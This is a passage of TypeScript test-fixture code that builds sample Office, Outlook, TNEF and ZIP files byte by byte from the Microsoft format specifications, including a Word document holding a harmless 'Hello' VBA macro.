            ...record(0x0047, utf16(m.name)),
            ...record(0x001a, text(m.name)),
            ...record(0x0032, utf16(m.name)),
            ...record(0x001c),
            ...record(0x0048),
            ...record(0x0031, u32(16)),
            ...record(0x001e, u32(0)),
            ...record(0x002c, u16(0xffff)),
            ...u16(m.procedural ? 0x0021 : 0x0022),
            ...u32(0),
            ...u16(0x002b),
            ...u32(0),
        ]),
        ...u16(0x0010),
        ...u32(0),
    ];
    const project = [
        'ID="{00000000-0000-0000-0000-000000000000}"',
        ...modules.filter((m) => shown.includes(m.name)).map((m) => (m.procedural ? `Module=${m.name}` : `Document=${m.name}/&H00000000`)),
        'Name="VBAProject"',
        'HelpContextID="0"',
        '',
        '[Host Extender Info]',
        '&H00000001={3832D640-CF90-11CF-8E43-00A0C911005A};VBE;&H00000000',
        '',
    ].join('\r\n');
    return [
        { name: 'PROJECT', data: Uint8Array.from(text(project)) },
        {
            name: 'VBA',
            items: [
                { name: '_VBA_PROJECT', data: bytes([0xcc, 0x61], u16(0xffff), [0], u16(0)) },
                { name: 'dir', data: vbaCompress(Uint8Array.from(dir)) },
                ...modules.map((m) => ({ name: m.name, data: bytes(Array(16).fill(0), vbaCompress(Uint8Array.from(text(m.source)))) })),
            ],
        },
    ];
}

/** Modules for a macro sample: a document's, with only the attributes Office writes, and one with code that shows a message. */
export const VBA_MODULES: VbaModuleSample[] = [
    {
        name: 'ThisDocument',
        procedural: false,
        source: [
            'Attribute VB_Name = "ThisDocument"',
            'Attribute VB_Base = "1Normal.ThisDocument"',
            'Attribute VB_GlobalNameSpace = False',
            'Attribute VB_Creatable = False',
            'Attribute VB_PredeclaredId = True',
            'Attribute VB_Exposed = True',
            'Attribute VB_TemplateDerived = True',
            'Attribute VB_Customizable = True',
            '',
        ].join('\r\n'),
    },
    {
        name: 'Module1',
        procedural: true,
        source: [
            'Attribute VB_Name = "Module1"',
            'Option Explicit',
            '',
            "' Says hello, as many times as it's asked: the same words over and over, for the compression to copy.",
            'Sub Hello(times As Integer)',
            '    Dim i As Integer',
            '    For i = 1 To times',
            '        MsgBox "Hello from the .chimera sample, number " & i & " of " & times & "."',
            '    Next i',
            'End Sub',
            '',
        ].join('\r\n'),
    },
];

/** A Word 97 document with a VBA project in its Macros storage, as Word keeps one. */
export function macroDocument(): Uint8Array {
    return word97Document([{ name: 'Macros', items: vbaProject(VBA_MODULES) }]);
}

/** A record of a PowerPoint stream ([MS-PPT] 2.3.1): version 15 when it holds others. */
export const pptRecord = (type: number, instance: number, body: ArrayLike<number>, version = 0): number[] => [
    ...u16((instance << 4) | version),
    ...u16(type),
    ...u32(body.length),
    ...Array.from(body),
];
const pptHolder = (type: number, instance: number, ...inside: number[][]) => pptRecord(type, instance, inside.flat(), 15);
const pptString = (instance: number, s: string) =>
    pptRecord(
        0x0fba,
        instance,
        [...s].flatMap((c) => u16(c.charCodeAt(0)))
    );
const pptText = (kind: number, s: string, marks: number[] = []) => [...pptRecord(0x0f9f, 0, u32(kind)), ...pptRecord(0x0fa8, 0, text(s)), ...marks];

/** A drawing of a presentation: the group that is the drawing, then a shape for each of `shapes`: its place, what it does, its text. */
function pptDrawing(id: number, shapes: { data?: number[]; text?: number[]; picture?: number }[]): number[] {
    const first = id * 1024;
    const group = pptHolder(0xf004, 0, pptRecord(0xf009, 0, new Array(16).fill(0), 1), pptRecord(0xf00a, 0, [...u32(first), ...u32(5)], 2));
    const made = shapes.map((s, i) =>
        pptHolder(
            0xf004,
            0,
            pptRecord(0xf00a, s.picture ? 75 : 1, [...u32(first + i + 1), ...u32(0xa00)], 2),
            s.picture ? pptRecord(0xf00b, 1, [...u16(0x4104), ...u32(s.picture)], 3) : [],
            pptRecord(0xf010, 0, [...u16(300 + i * 1200), ...u16(300), ...u16(5400), ...u16(1300 + i * 1200)]),
            s.data ? pptHolder(0xf011, 0, s.data) : [],
            s.text ? pptHolder(0xf00d, 0, s.text) : []
        )
    );
    return pptHolder(0x040c, 0, pptHolder(0xf002, 0, pptRecord(0xf008, id, [...u32(shapes.length + 1), ...u32(first + shapes.length)]), pptHolder(0xf003, 0, group, ...made)));
}

/** What the sample presentation's slides say, as the preview shows it. */
export const PRESENTATION_TEXT = ['Slide 1: Chimera', "The lion's part", 'Notes: Say hello first', 'Comment by Ace: Which goat?', '', 'Slide 2: The goat (hidden)', 'Page 2'].join('\n');

/**
 * A PowerPoint 97 presentation ([MS-PPT]), saved twice: a master, two slides (the second hidden, and rewritten by the
 * second save, which leaves its first version in the file), notes for the first and a comment on it, a shape that
 * leads to a web page when it's clicked (or runs a program: `runs`), a picture in the Pictures stream, an embedded workbook and a macro project, both
 * compressed. With a password (`lock`), it's saved once.
 */
export function presentation({ last = -1, first = 0, runs = '', lock }: { last?: number; first?: number; runs?: string; lock?: OldLock } = {}): Uint8Array {
    const image = png(8, 8, (x, y) => [x * 32, y * 32, 128]);
    const uid = Array.from(md5(image));
    const blip = pptRecord(0xf01e, 0x6e0, [...uid, 0xff, ...Array.from(image)]);
    const slideAtom = (layout: number, master: number, notes: number) => pptRecord(0x03ef, 0, [...u32(layout), ...new Array(8).fill(0), ...u32(master), ...u32(notes), ...u16(7), ...u16(0)], 2);
    const persistAtom = (persist: number, texts: number, id: number) => pptRecord(0x03f3, 0, [...u32(persist), ...u32(4), ...u32(texts), ...u32(id), ...u32(0)]);
    const scheme = pptRecord(0x07f0, 1, [0xffffff, 0, 0x808080, 0, 0x99cc00, 0xcc3333, 0xffcccc, 0xb2b2b2].flatMap(u32));
    const MASTER = 0x80000000;
    const compressed = (data: Uint8Array) => pptRecord(0x1011, 1, [...u32(data.length), ...Array.from(deflate(data))]);

    const document = pptHolder(
        0x03e8,
        0,
        // 10 by 7.5 inches, in 576ths; notes the other way up; zoomed to 5/10; slides numbered from 1.
        pptRecord(0x03e9, 0, [...u32(5760), ...u32(4320), ...u32(4320), ...u32(5760), ...u32(5), ...u32(10), ...u32(0), ...u32(0), ...u16(1), ...u16(0), 0, 0, 0, 1], 1),
        pptHolder(
            0x0409,
            0,
            pptRecord(0x040a, 0, u32(3)),
            pptHolder(0x0fd7, 0, pptRecord(0x0fd3, 0, u32(1)), pptString(0, 'The lion'), pptString(1, runs || 'https://example.com/')),
            pptHolder(
                0x0fcc,
                0,
                pptRecord(0x0fcd, 0, new Array(8).fill(0)),
                pptRecord(0x0fc3, 0, [...u32(1), ...u32(0), ...u32(2), ...u32(3), ...u32(6), ...u32(0)], 1),
                pptString(1, 'Worksheet'),
                pptString(2, 'Excel.Sheet.8'),
                pptString(3, 'Microsoft Excel Worksheet'),
                // The metafile that stands for it: its mapping mode and size, then the metafile without a .wmf file's header.
                pptRecord(0x0fc1, 0, [...u16(8), ...u16(7620), ...u16(5080), ...wmfPicture().subarray(22)])
            )
        ),
        pptHolder(0x03f2, 0, pptHolder(0x07d5, 0, pptRecord(0x0fb7, 0, [...utf16z('Arial'), ...new Array(52).fill(0), 0, 0, 4, 0x22]))),
        pptHolder(
            0x040b,
            0,
            pptHolder(
                0xf000,
                0,
                pptRecord(0xf006, 0, [...u32(5 * 1024), ...u32(2), ...u32(9), ...u32(4), ...u32(1), ...u32(5)]),
                pptHolder(0xf001, 1, pptRecord(0xf007, 6, [6, 6, ...uid, ...u16(0xff), ...u32(blip.length), ...u32(1), ...u32(0), 0, 0, 0, 0], 2))
            )
        ),
        pptHolder(0x0ff0, 1, persistAtom(2, 0, MASTER)),
        pptHolder(0x07d0, 0, pptHolder(0x03ff, 1, pptRecord(0x0400, 0, [...u32(7), ...u32(1), ...u32(2)], 2))),
        pptHolder(0x0ff0, 0, persistAtom(3, 1, 256), pptText(0, 'Chimera'), persistAtom(4, 0, 257)),
        pptHolder(0x0ff0, 2, persistAtom(5, 0, 256)),
        pptRecord(0x03ea, 0, [])
    );
    const master = pptHolder(0x03f8, 0, slideAtom(1, 0, 0), scheme, pptDrawing(1, []), scheme);
    const program = pptHolder(0x0ff2, 0, pptRecord(0x0ff3, 0, [...u32(0), ...u32(1), runs ? 2 : 4, 0, 0, 0, runs ? 0xff : 8, 0, 0, 0]));
    const comment = pptHolder(
        0x2ee0,
        0,
        pptString(0, 'Ace'),
        pptString(1, 'Which goat?'),
        pptString(2, 'A'),
        pptRecord(0x2ee1, 0, [...u32(1), ...[1999, 12, 2, 28, 10, 30, 0, 0].flatMap(u16), ...u32(10), ...u32(10)])
    );
    const slideOne = pptHolder(
        0x03ee,
        0,
        slideAtom(0, MASTER, 256),
        pptDrawing(2, [{ text: pptRecord(0x0f9e, 0, u32(0)) }, { text: pptText(4, "The lion's part"), data: program }, { picture: 1 }]),
        scheme,
        pptHolder(0x1388, 0, pptHolder(0x138a, 0, pptString(0, '___PPT10'), pptRecord(0x138b, 0, comment)))
    );
    const slideTwo = (title: string) =>
        pptHolder(
            0x03ee,
            0,
            slideAtom(0, MASTER, 0),
            pptRecord(0x03f9, 0, [...u32(0), ...u32(0), 0, 0, ...u16(4), 1, 0, 0, 0]),
            pptDrawing(3, [{ text: pptText(0, title) }, { text: pptText(4, 'Page *', pptRecord(0x0fd8, 0, u32(5))) }]),
            scheme
        );
    const notes = pptHolder(0x03f0, 0, pptRecord(0x03f1, 0, [...u32(256), ...u16(7), ...u16(0)], 1), pptDrawing(4, [{ text: pptText(2, 'Say hello first') }]), scheme);
    const macros = compoundFile(vbaProject([{ name: 'Module1', procedural: true, source: 'Sub Hello()\r\n    MsgBox "Hello"\r\nEnd Sub\r\n' }]));

    const stream: number[] = [];
    const put = (r: number[]) => {
        const at = stream.length;
        for (const v of r) stream.push(v);
        return at;
    };
    const save = (before: number, id: number, places: number[], session = 0) => {
        const directory = put(pptRecord(0x1772, 0, [...u32((places.length << 20) | id), ...places.flatMap(u32)]));
        return put(pptRecord(0x0ff5, 0, [...u32(256), ...u16(0), 0, 3, ...u32(before), ...u32(directory), ...u32(1), ...u32(8), ...u16(1), ...u16(0), ...(session ? u32(session) : [])]));
    };
    const objects = (title: string) => [document, master, slideOne, slideTwo(title), notes, compressed(excelWorkbook()), compressed(macros)].map(put);
    let two: number;
    const places = new Map<number, number>();
    if (lock) {
        // One that's encrypted is saved whole, once, with how it is as an object of its own.
        const at = objects('The goat');
        at.forEach((x, i) => places.set(i + 1, x));
        two = save(0, 1, [...at, put(pptRecord(0x2f14, 0, lock.header, 15))], 8);
    } else two = save(save(first, 1, objects('The snake')), 4, [put(slideTwo('The goat'))]);
    const user = 'Ace';
    const items = [
        {
            name: 'Current User',
            data: Uint8Array.from([
                ...pptRecord(0x0ff6, 0, [
                    ...u32(20),
                    ...u32(lock ? 0xf3d1c4df : 0xe391c05f),
                    ...u32(last < 0 ? two : last),
                    ...u16(user.length),
                    ...u16(0x03f4),
                    3,
                    0,
                    ...u16(0),
                    ...text(user),
                    ...u32(8),
                ]),
                ...[...user].flatMap((c) => u16(c.charCodeAt(0))),
            ]),
        },
        { name: 'PowerPoint Document', data: Uint8Array.from(stream) },
        { name: 'Pictures', data: Uint8Array.from(blip) },
        ...(lock?.properties ? [{ name: '\x05SummaryInformation', data: summaryInformation('Chimera sample', 'Ace', 'Microsoft PowerPoint') }] : []),
    ];
    return compoundFile(lock ? lockPresentation(items, lock, places) : items, classBytes('{64818D10-4F9B-11CF-86EA-00AA00B929E8}'));
}

/** The 207 bytes the LZFu dictionary starts with ([MS-OXRTFCP] 2.1.3.1.1). */
const RTF_PREBUFFER = text(
    '{\\rtf1\\ansi\\mac\\deff0\\deftab720{\\fonttbl;}{\\f0\\fnil \\froman \\fswiss \\fmodern \\fscript \\fdecor MS Sans SerifSymbolArialTimes New RomanCourier{\\colortbl\\red0\\green0\\blue0\r\n\\par \\pard\\plain\\f0\\fs20\\b\\i\\u\\tab\\tx'
);

/**
 * RTF compressed as Outlook keeps a message's body ([MS-OXRTFCP]): a 16-byte header (the size after its first 4 bytes,
 * the size decompressed, "LZFu", the CRC of what follows), then groups of eight tokens after a flag byte, each the
 * longest copy (2 to 17 bytes) from the 4,096-byte dictionary, which starts with the prebuffer, or a byte as it is; then
 * a copy from where the next byte would go, which ends it.
 */
export function lzfuCompress(rtf: Uint8Array): Uint8Array {
    const dictionary = new Uint8Array(4096);
    dictionary.set(RTF_PREBUFFER);
    let write = RTF_PREBUFFER.length;
    // How much of the dictionary has been written, so a copy reads only what's there.
    let filled = RTF_PREBUFFER.length;
    const body: number[] = [];
    let pos = 0;
    let done = false;
    while (!done) {
        const flagAt = body.push(0) - 1;
        for (let bit = 0; bit < 8; bit++) {
            if (pos >= rtf.length) {
                body[flagAt] |= 1 << bit;
                body.push((write >> 4) & 0xff, (write & 15) << 4);
                done = true;
                break;
            }
            let best = 0;
            let from = 0;
            for (let back = 1; back <= Math.min(filled, 4095); back++) {
                const c = (write - back) & 0xfff;
                let n = 0;
                // The copy may run into what it writes, as the decompressor reads it.
                while (n < 17 && pos + n < rtf.length && (n < back ? dictionary[(c + n) & 0xfff] : rtf[pos + n - back]) === rtf[pos + n]) n++;
                if (n > best) [best, from] = [n, c];
            }
            const count = best >= 2 ? best : 1;
            if (best >= 2) {
                body[flagAt] |= 1 << bit;
                body.push(from >> 4, ((from & 15) << 4) | (best - 2));
            } else body.push(rtf[pos]);
            for (let i = 0; i < count; i++) {
                dictionary[write] = rtf[pos++];
                write = (write + 1) & 0xfff;
                filled = Math.min(4096, filled + 1);
            }
        }
    }
    const crc = ~crc32(Uint8Array.from(body), 0xffffffff) >>> 0;
    return bytes(u32(body.length + 12), u32(rtf.length), text('LZFu'), u32(crc), body);
}

/** A MAPI property for outlookMessage: its ID, its type, and its value (bytes for a stream, a number for one that fits). */
export interface MsgPropertySample {
    id: number;
    type: number;
    value: Uint8Array | number | bigint;
    /** The size the list gives a stream's value, when it isn't the stream's own. */
    size?: number;
}

/** Text as an Outlook message keeps it: UTF-16 (type 0x001F). */
export const msgText = (id: number, s: string): MsgPropertySample => ({ id, type: 0x001f, value: Uint8Array.from(Array.from(s, (c) => u16(c.charCodeAt(0))).flat()) });

/**
 * A property list and its streams ([MS-OXMSG] 2.4): the header (`header`, 32, 24 or 8 bytes), then 16 bytes for each
 * property (its tag, flags 6: readable and writable, then the value, or for a stream its size, counting text's ending
 * zero), and the streams, "__substg1.0_" and the tag.
 */
function msgProperties(props: MsgPropertySample[], header: number[]): CompoundItem[] {
    const list = [...header];
    const items: CompoundItem[] = [];
    for (const p of props) {
        list.push(...u32(((p.id << 16) | p.type) >>> 0), ...u32(6));
        if (p.value instanceof Uint8Array) {
            list.push(...u32(p.size ?? p.value.length + (p.type === 0x001f ? 2 : 0)), ...u32(0));
            items.push({ name: `__substg1.0_${hex(p.id, 4)}${hex(p.type, 4)}`, data: p.value });
        } else {
            const v = BigInt(p.value);
            list.push(...u32(Number(v & 0xffffffffn)), ...u32(Number(v >> 32n)));
        }
    }
    return [{ name: '__properties_version1.0', data: Uint8Array.from(list) }, ...items];
}

/** What outlookMessage puts in a message, each part changeable for a test. */
export interface MsgSample {
    properties: MsgPropertySample[];
    recipients: MsgPropertySample[][];
    attachments: MsgPropertySample[][];
    /** Named properties: each one's number in the common set (PSETID_Common), from 0x8000 on. */
    named: number[];
    /** Messages attached: which attachment each is, by its place. */
    embedded?: { attachment: number; message: MsgSample }[];
    /** The counts the header gives, when they aren't the real ones. */
    said?: { recipients: number; attachments: number };
    /** More in the root storage. */
    extra?: CompoundItem[];
}

/** 1997-04-23 14:02:10 UTC, as a FILETIME. */
const SENT = (BigInt(Date.UTC(1997, 3, 23, 14, 2, 10)) + 11644473600000n) * 10000n;

/** The sample message's parts: an email from the .chimera sample to one recipient, its body as text and as RTF, a text file attached. */
export function outlookMessageParts(): MsgSample {
    const rtf = text('{\\rtf1\\ansi\\ansicpg1252\\deff0{\\fonttbl{\\f0\\fswiss Arial;}}\\pard\\f0\\fs20 The body, as RTF. The body, as RTF, again.\\par\r\n}');
    return {
        properties: [
            msgText(0x001a, 'IPM.Note'),
            msgText(0x0037, 'Chimera sample message'),
            msgText(0x0c1a, 'Chimera'),
            msgText(0x0c1f, 'sample@example.com'),
            msgText(0x0e04, 'Reader'),
            { id: 0x0039, type: 0x0040, value: SENT },
            { id: 0x0e07, type: 0x0003, value: 0x11 },
            msgText(0x1000, 'The body, as text.\r\nIt has two lines.'),
            { id: 0x1009, type: 0x0102, value: lzfuCompress(Uint8Array.from(rtf)) },
        ],
        recipients: [[msgText(0x3001, 'Reader'), msgText(0x3003, 'reader@example.com'), { id: 0x0c15, type: 0x0003, value: 1 }]],
        attachments: [
            [
                msgText(0x3707, 'notes.txt'),
                msgText(0x3704, 'NOTES.TXT'),
                { id: 0x3705, type: 0x0003, value: 1 },
                { id: 0x3701, type: 0x0102, value: Uint8Array.from(text('Notes attached to the .chimera sample message.\r\n')) },
            ],
        ],
        named: [],
    };
}

/**
 * An Outlook message ([MS-OXMSG]) in a compound file: the message's properties, its recipients' and attachments'
 * storages, and the named properties' map (__nameid_version1.0: the common set's GUID, an entry for each, no names).
 */
export function outlookMessage(parts = outlookMessageParts()): Uint8Array {
    const common = [0x08, 0x20, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46];
    return compoundFile([
        {
            name: '__nameid_version1.0',
            items: [
                { name: '__substg1.0_00020102', data: Uint8Array.from(common) },
                // Each: the number, then the property's index (from 0x8000), the set (3: the first GUID listed) and 0: a number, not a name.
                { name: '__substg1.0_00030102', data: Uint8Array.from(parts.named.flatMap((lid, i) => [...u32(lid), ...u32((i << 16) | (3 << 1))])) },
                { name: '__substg1.0_00040102', data: new Uint8Array(0) },
            ],
        },
        ...messageItems(parts, true),
        ...(parts.extra ?? []),
    ]);
}

/** A message's property list (its header 32 bytes, or 24 for one attached), recipients and attachments. */
function messageItems(parts: MsgSample, top: boolean): CompoundItem[] {
    const n = (i: number) => hex(i, 8);
    const said = parts.said ?? { recipients: parts.recipients.length, attachments: parts.attachments.length };
    const counts = [...u32(parts.recipients.length), ...u32(parts.attachments.length), ...u32(said.recipients), ...u32(said.attachments)];
    return [
        ...msgProperties(parts.properties, [...Array(8).fill(0), ...counts, ...(top ? Array(8).fill(0) : [])]),
        ...parts.recipients.map((r, i) => ({ name: `__recip_version1.0_#${n(i)}`, items: msgProperties(r, Array(8).fill(0)) })),
        ...parts.attachments.map((a, i) => {
            const inner = parts.embedded?.find((e) => e.attachment === i);
            return {
                name: `__attach_version1.0_#${n(i)}`,
                items: [...msgProperties(a, Array(8).fill(0)), ...(inner ? [{ name: '__substg1.0_3701000D', items: messageItems(inner.message, false) }] : [])],
            };
        }),
    ];
}

/** A TNEF attribute for tnefStream: its level (1 the message, 2 an attachment), ID and data; `checksum` and `length` when they aren't the true ones. */
export interface TnefAttribute {
    level: 1 | 2;
    id: number;
    data: ArrayLike<number>;
    checksum?: number;
    length?: number;
}

/**
 * A TNEF stream ([MS-OXTNEF] 2.1.3): the signature 0x223E9F78 and a legacy key, then each attribute: its level, ID and
 * length, the data, and a checksum, the sum of the data's bytes modulo 65,536.
 */
export function tnefStream(attributes: TnefAttribute[], key = 0x5a5a): Uint8Array {
    const out = [0x78, 0x9f, 0x3e, 0x22, ...u16(key)];
    for (const a of attributes) {
        const data = Array.from(a.data);
        const sum = data.reduce((s, x) => s + x, 0) & 0xffff;
        out.push(a.level, ...u32(a.id), ...u32(a.length ?? data.length));
        for (const x of data) out.push(x);
        out.push(...u16(a.checksum ?? sum));
    }
    return Uint8Array.from(out);
}

/** A MAPI property for tnefProperties: its type and ID, its name when the ID is 0x8000 or more, and its values, each as bytes. */
export interface TnefProperty {
    type: number;
    id: number;
    named?: { set: number[]; lid?: number; name?: string };
    values: number[][];
}

/** The common property set, PSETID_Common {00062008-0000-0000-C000-000000000046}, as its 16 bytes. */
const PSETID_COMMON = [0x08, 0x20, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46];
/** PS_PUBLIC_STRINGS {00020329-0000-0000-C000-000000000046}, where the categories are. */
const PS_PUBLIC_STRINGS = [0x29, 0x03, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46];
/** IID_IMessage {00020307-0000-0000-C000-000000000046}: an object property that holds a message, as a TNEF stream. */
export const IID_IMESSAGE = [0x07, 0x03, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46];

/**
 * A property list (MsgPropertyList, [MS-OXTNEF] 2.1.3.4): the count, then each property's tag (type, then ID), its name
 * if it's named (the set's GUID, 0 and a number, or 1 and a UTF-16 string with its length), and its value. Fixed-size
 * values come padded to 4 bytes, after a count for several; text, bytes and objects come as a count, then each one's
 * size, bytes and padding.
 */
export function tnefProperties(props: TnefProperty[]): number[] {
    const out = [...u32(props.length)];
    for (const p of props) {
        out.push(...u16(p.type), ...u16(p.id));
        if (p.named) {
            out.push(...p.named.set);
            if (p.named.name === undefined) out.push(...u32(0), ...u32(p.named.lid ?? 0));
            else {
                const name = utf16z(p.named.name);
                out.push(...u32(1), ...u32(name.length), ...pad4(name));
            }
        }
        const base = p.type & 0xfff;
        if ([0x001e, 0x001f, 0x0102, 0x000d].includes(base)) {
            out.push(...u32(p.values.length));
            for (const v of p.values) out.push(...u32(v.length), ...pad4(v));
        } else {
            if (p.type & 0x1000) out.push(...u32(p.values.length));
            for (const v of p.values) out.push(...pad4(v));
        }
    }
    return out;
}

/** A property of UTF-16 text (PtypString), ending in a zero. */
export const tnefText = (id: number, s: string): TnefProperty => ({ type: 0x001f, id, values: [utf16z(s)] });
/** A property of 32-bit number (PtypInteger32). */
export const tnefLong = (id: number, v: number): TnefProperty => ({ type: 0x0003, id, values: [u32(v)] });
/** A date as TNEF's attributes keep one (DTR): year, month, day, hour, minute, second, day of the week. */
export const tnefDate = (...parts: [number, number, number, number, number, number, number]) => parts.flatMap(u16);
/** A string attribute: 8-bit text ending in a zero. */
export const tnefString = (s: string) => [...text(s), 0];

/** The sample message's attributes, each changeable for a test. */
export function tnefAttributes(): TnefAttribute[] {
    const rtf = text('{\\rtf1\\ansi\\ansicpg1252\\deff0{\\fonttbl{\\f0\\fswiss Arial;}}\\pard\\f0\\fs20 The body, as RTF. The body, as RTF, again.\\par\r\n}');
    const [name, address] = [tnefString('Chimera'), tnefString('SMTP:sample@example.com')];
    // TRP: a one-off address (4), the whole length, the name's and address's lengths, both, then 8 zeros.
    const from = [...u16(4), ...u16(16 + name.length + address.length), ...u16(name.length), ...u16(address.length), ...name, ...address, ...Array(8).fill(0)];
    const sent = tnefDate(1997, 4, 23, 14, 2, 10, 3);
    const notes = text('Notes attached to the .chimera sample message.\r\n');
    const inner = tnefStream([
        { level: 1, id: 0x00089006, data: u32(0x00010000) },
        { level: 1, id: 0x00069007, data: [...u32(1252), ...u32(0)] },
        { level: 1, id: 0x00078008, data: tnefString('IPM.Note') },
        { level: 1, id: 0x00018004, data: tnefString('The note forwarded') },
        { level: 1, id: 0x00069003, data: tnefProperties([tnefText(0x1000, 'A message attached to the sample.')]) },
    ]);
    return [
        { level: 1, id: 0x00089006, data: u32(0x00010000) },
        { level: 1, id: 0x00069007, data: [...u32(1252), ...u32(0)] },
        // The old Microsoft Mail name for IPM.Note, as the spec maps it (2.1.3.3.1).
        { level: 1, id: 0x00078008, data: tnefString('IPM.Microsoft Mail.Note') },
        { level: 1, id: 0x00008000, data: from },
        { level: 1, id: 0x00018004, data: tnefString('Chimera sample message') },
        { level: 1, id: 0x00038005, data: sent },
        { level: 1, id: 0x0004800d, data: u16(2) },
        // Read, and with attachments.
        { level: 1, id: 0x00068007, data: [0xa0] },
        {
            level: 1,
            id: 0x00069004,
            data: [...u32(1), ...tnefProperties([tnefText(0x3001, 'Reader'), { type: 0x001e, id: 0x3002, values: [tnefString('SMTP')] }, tnefText(0x3003, 'reader@example.com'), tnefLong(0x0c15, 1)])],
        },
        {
            level: 1,
            id: 0x00069003,
            data: tnefProperties([
                tnefText(0x0037, 'Chimera sample message'),
                tnefText(0x1000, 'The body, as text.\r\nIt has two lines.'),
                { type: 0x0102, id: 0x1009, values: [Array.from(lzfuCompress(Uint8Array.from(rtf)))] },
                { type: 0x0040, id: 0x0039, values: [[...u32(Number(SENT & 0xffffffffn)), ...u32(Number(SENT >> 32n))]] },
                tnefLong(0x0017, 1),
                tnefLong(0x3fde, 1252),
                // PidLidAgingDontAgeMe, a yes or no named by a number in the common set.
                { type: 0x000b, id: 0x8000, named: { set: PSETID_COMMON, lid: 0x850e }, values: [u16(1)] },
                // The categories: several strings, named by a string, "Keywords", in PS_PUBLIC_STRINGS.
                { type: 0x101f, id: 0x8001, named: { set: PS_PUBLIC_STRINGS, name: 'Keywords' }, values: [utf16z('Samples'), utf16z('Formats')] },
            ]),
        },
        // A file: not placed in the body.
        { level: 2, id: 0x00069002, data: [...u16(1), ...u32(0xffffffff), ...u16(0), ...u16(0), ...u32(0)] },
        { level: 2, id: 0x00018010, data: tnefString('NOTES.TXT') },
        { level: 2, id: 0x00038013, data: sent },
        { level: 2, id: 0x0006800f, data: notes },
        // The picture that stands for it in the body.
        { level: 2, id: 0x00068011, data: wmfPicture() },
        {
            level: 2,
            id: 0x00069005,
            data: tnefProperties([tnefText(0x3707, 'notes.txt'), tnefLong(0x3705, 1), { type: 0x001e, id: 0x370e, values: [tnefString('text/plain')] }, tnefLong(0x0e20, notes.length)]),
        },
        // A message attached (method 5): its TNEF stream in the object property, after IID_IMessage.
        { level: 2, id: 0x00069002, data: [...u16(1), ...u32(0xffffffff), ...u16(0), ...u16(0), ...u32(0)] },
        {
            level: 2,
            id: 0x00069005,
            data: tnefProperties([tnefText(0x3001, 'The note forwarded'), tnefLong(0x3705, 5), { type: 0x000d, id: 0x3701, values: [[...IID_IMESSAGE, ...inner]] }]),
        },
    ];
}

/** A TNEF stream (winmail.dat) of the sample message: an email from the .chimera sample to one recipient, a text file and a message attached. */
export function tnefFile(attributes = tnefAttributes()): Uint8Array {
    return tnefStream(attributes);
}

/** A file for zipArchive: its name, its data, and how it's packed. */
export interface ZipFile {
    name: string;
    data: Uint8Array;
    /** 0 stored, 8 Deflate (fixed codes, the data as literals), 10 PKWARE DCL implode. */
    method?: 0 | 8 | 10;
    /** Sizes and CRC in a descriptor after the data, its header leaving them 0 (flag 8). */
    descriptor?: boolean;
    /** The name in UTF-8 (flag 0x800), not code page 437. */
    utf8?: boolean;
    /** Extra fields in its own header, and in the directory. */
    extra?: number[];
    directoryExtra?: number[];
    /** Its Unix mode: made on Unix, then. */
    mode?: number;
    /** Encrypted with this password: with PKWARE's old cipher, or WinZip's AES of this strength (AE-2, so with no CRC; `ae1`, with one). */
    password?: string;
    aes?: 1 | 2 | 3;
    ae1?: boolean;
}

/** A ZIP extra field: its ID, its size and its data. */
export const zipExtra = (id: number, ...data: number[]) => [...u16(id), ...u16(data.length), ...data];

/**
 * A ZIP archive (PKWARE's APPNOTE): each file's header and data (and descriptor), then the directory, then the end
 * record with `comment`. Dates are 1997-04-23 14:02:10, made on MS-DOS (ZIP64: Unix). `prefix` goes before it all, as a
 * self-extractor's program does, with the offsets counting from after it; `zip64` writes ZIP64's end record and
 * locator, and each directory entry's header offset as 0xFFFFFFFF with the real one in a ZIP64 extra field.
 */
export function zipArchive(files: ZipFile[], { comment = '', prefix = [], zip64 = false }: { comment?: string; prefix?: number[]; zip64?: boolean } = {}): Uint8Array {
    const [date, time] = [(17 << 9) | (4 << 5) | 23, (14 << 11) | (2 << 5) | 5];
    const local: number[] = [];
    const central: number[] = [];
    for (const f of files) {
        const real = f.method ?? 0;
        const plain = real === 8 ? fixedDeflate(Array.from(f.data)) : real === 10 ? Array.from(implode(f.data)) : Array.from(f.data);
        const aes = f.password !== undefined && f.aes ? f.aes : 0;
        const method = aes ? 99 : real;
        const crc = aes && !f.ae1 ? 0 : crc32(f.data);
        const packed = aes ? lockZipAes(plain, f.password!, aes as 1 | 2 | 3) : f.password !== undefined ? lockZipCrypto(plain, f.password, f.descriptor ? time >>> 8 : crc >>> 24) : plain;
        const locked = aes ? zipExtra(0x9901, ...u16(f.ae1 ? 1 : 2), ...text('AE'), aes, ...u16(real)) : [];
        const name = f.utf8 ? Array.from(new TextEncoder().encode(f.name)) : text(f.name);
        const flags = (f.password !== undefined ? 1 : 0) | (f.descriptor ? 8 : 0) | (f.utf8 ? 0x800 : 0);
        const at = local.length;
        const sizes = f.descriptor ? [...u32(0), ...u32(0), ...u32(0)] : [...u32(crc), ...u32(packed.length), ...u32(f.data.length)];
        // ZIP64 needs version 4.5 to read it, AES 5.1; the rest, 2.0.
        const needed = aes ? 51 : zip64 ? 45 : 20;
        local.push(
            ...text('PK\x03\x04'),
            ...u16(needed),
            ...u16(flags),
            ...u16(method),
            ...u16(time),
            ...u16(date),
            ...sizes,
            ...u16(name.length),
            ...u16((f.extra?.length ?? 0) + locked.length),
            ...name,
            ...(f.extra ?? []),
            ...locked
        );
        for (const b of packed) local.push(b);
        if (f.descriptor) local.push(...text('PK\x07\x08'), ...u32(crc), ...u32(packed.length), ...u32(f.data.length));
        const extra = [...(zip64 ? [...u16(1), ...u16(8), ...u32(at), ...u32(0)] : []), ...(f.directoryExtra ?? []), ...locked];
        central.push(
            ...text('PK\x01\x02'),
            // Made on MS-DOS, or for ZIP64 on Unix, as Python makes them: Info-ZIP's UnZip 6.0 takes a UTF-8 name from
            // MS-DOS for code page 437 when there's a ZIP64 extra field, and says the names disagree.
            ...u16(needed | ((zip64 || f.mode ? 3 : 0) << 8)),
            ...u16(needed),
            ...u16(flags),
            ...u16(method),
            ...u16(time),
            ...u16(date),
